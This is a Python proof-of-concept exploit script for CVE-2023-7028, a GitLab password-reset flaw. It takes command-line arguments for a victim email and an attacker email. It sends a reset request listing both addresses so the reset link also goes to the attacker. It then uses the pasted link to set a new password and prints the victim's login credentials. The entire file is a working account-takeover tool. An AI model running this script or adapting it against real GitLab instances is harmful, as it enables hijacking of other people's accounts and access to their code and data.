#!/usr/bin/env python3
"""CVE-2023-7028 PoC"""

import argparse
import re
from random import choice
from urllib.parse import urlparse, urlencode

import requests

requests.packages.urllib3.disable_warnings()


class CVE_2023_7028:
    def __init__(self, url, target, evil):
        self.url = urlparse(url)
        self.target = target
        self.evil = evil
        self.s = requests.session()

    def get_authenticity_token(self, code=''):
        try:
            print('[DEBUG] Getting authenticity_token ...')
            endpoint = f'/users/password/edit?reset_password_token={code}'
            html = self.s.get(
                f'{self.url.scheme}://{self.url.netloc}/{endpoint}',
                verify=False,
            ).text
            regex = r'<input type="hidden" name="authenticity_token" value="(.*?)" autocomplete="off" />'
            token = re.findall(regex, html)[0]
            print(f'[DEBUG] authenticity_token = {token}')
            return token
        except Exception:
            print('[DEBUG] Failed ... quitting')
            return None

    def get_csrf_token(self):
        try:
            print('[DEBUG] Getting CSRF token ...')
            html = self.s.get(
                f'{self.url.scheme}://{self.url.netloc}/users/password/new',
                verify=False,
            ).text
            regex = r'<meta name="csrf-token" content="(.*?)" />'
            token = re.findall(regex, html)[0]
            print(f'[DEBUG] CSRF token = {token}')
            return token
        except Exception:
            print('[DEBUG] Failed ... quitting')
            return None

    def ask_reset(self):
        token = self.get_csrf_token()
        if not token:
            return False

        query_string = urlencode({
            'authenticity_token': token,
            'user[email][]': [self.target, self.evil],
        }, doseq=True)

        head = {
            'Origin': f'{self.url.scheme}://{self.url.netloc}',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Referer': f'{self.url.scheme}://{self.url.netloc}/users/password/new',
            'Connection': 'close',
            'Accept-Language': 'en-US,en;q=0.5',
        }

        print('[DEBUG] Sending reset password request')
        html = self.s.post(
            f'{self.url.scheme}://{self.url.netloc}/users/password',
            data=query_string,
            headers=head,
            verify=False,
        ).text
        sended = 'If your email address exists in our database' in html
        if sended:
            print(f'[DEBUG] Emails sent to {self.target} and {self.evil}')
        else:
            print('[DEBUG] Failed ... quitting')
        return sended

    def parse_email(self, content):
        try:
            pattern = re.compile(r'/users/password/edit\?reset_password_token=(.*?)"')
            return pattern.findall(content)[0]
        except Exception:
            return None

    def get_code(self):
        """Chỉ chế độ thủ công: người dùng paste link reset."""
        link = input('\tPaste reset link received by mail: ').strip()
        pattern = re.compile(
            r'(https?://[^"]+/users/password/edit\?reset_password_token=([^"]+))'
        )
        match = pattern.findall(link)
        if len(match) != 1:
            print('[DEBUG] Invalid link')
            return None
        return match[0][1]

    def reset_password(self, password=None):
        code = self.get_code()
        if not code:
            print('[DEBUG] Failed ... quitting')
            return False

        charset = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
        if password is None:
            password = ''.join(choice(charset) for _ in range(20))

        authenticity_token = self.get_authenticity_token(code)
        if authenticity_token is None:
            return False

        print(f'[DEBUG] Changing password to {password}')
        html = self.s.post(
            f'{self.url.scheme}://{self.url.netloc}/users/password',
            verify=False,
            data={
                '_method': 'put',
                'authenticity_token': authenticity_token,
                'user[reset_password_token]': code,
                'user[password]': password,
                'user[password_confirmation]': password,
            },
        ).text
        if 'Your password has been changed successfully.' in html:
            print('[DEBUG] CVE-2023-7028 succeeded')
            print(f'\tURL:      {self.url.scheme}://{self.url.netloc}/users/sign_in')
            print(f'\tUsername: {self.target}')
            print(f'\tPassword: {password}')
            return True
        print('[DEBUG] Failed ... quitting')
        return False


def parse_args():
    parser = argparse.ArgumentParser(
        description='CVE-2023-7028 PoC (manual mail only)'
    )
    parser.add_argument('-u', '--url', required=True, help='GitLab URL')
    parser.add_argument('-t', '--target', required=True, help='Victim email')
    parser.add_argument('-e', '--evil', required=True, help='Attacker email (bắt buộc)')
    parser.add_argument('-p', '--password', default=None, help='New password')
    return parser.parse_args()


if __name__ == '__main__':
    args = parse_args()
    exploit = CVE_2023_7028(
        url=args.url,
        target=args.target,
        evil=args.evil,
    )
    if not exploit.ask_reset():
        exit(1)
    exploit.reset_password(password=args.password)